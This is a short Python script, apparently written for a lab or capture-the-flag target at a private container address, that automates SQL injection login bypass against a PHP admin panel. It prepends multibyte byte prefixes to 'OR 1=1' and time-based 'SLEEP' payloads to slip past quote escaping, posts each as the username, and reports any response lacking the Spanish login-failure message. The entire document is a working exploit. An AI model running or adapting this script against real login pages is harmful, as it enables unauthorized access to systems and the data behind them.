import requests
url="http://172.17.0.2/panel/index.php"
prefixes=[b"\xbf", b"\xdf", b"\x81", b"\x95", b"\xa1", b"\xaa", b"\x81\x5c"]
payloads=[]
for pre in prefixes:
    payloads.append(pre+b"' OR 1=1-- -")
    payloads.append(pre+b"' OR SLEEP(2)-- -")
    payloads.append(b"admin"+pre+b"' OR 1=1-- -")
    payloads.append(pre+b"' OR 1=1#")
for p in payloads:
    data=b"username="+requests.utils.quote(p, safe='').encode()+b"&password=x"
    r=requests.post(url,data=data,headers={"Content-Type":"application/x-www-form-urlencoded"},timeout=6)
    ok = "Credenciales incorrectas" not in r.text
    if ok or r.status_code!=200:
        print("HIT",p,r.status_code,len(r.content),r.headers.get("Location"))
    # print something summary
print("tested",len(payloads))
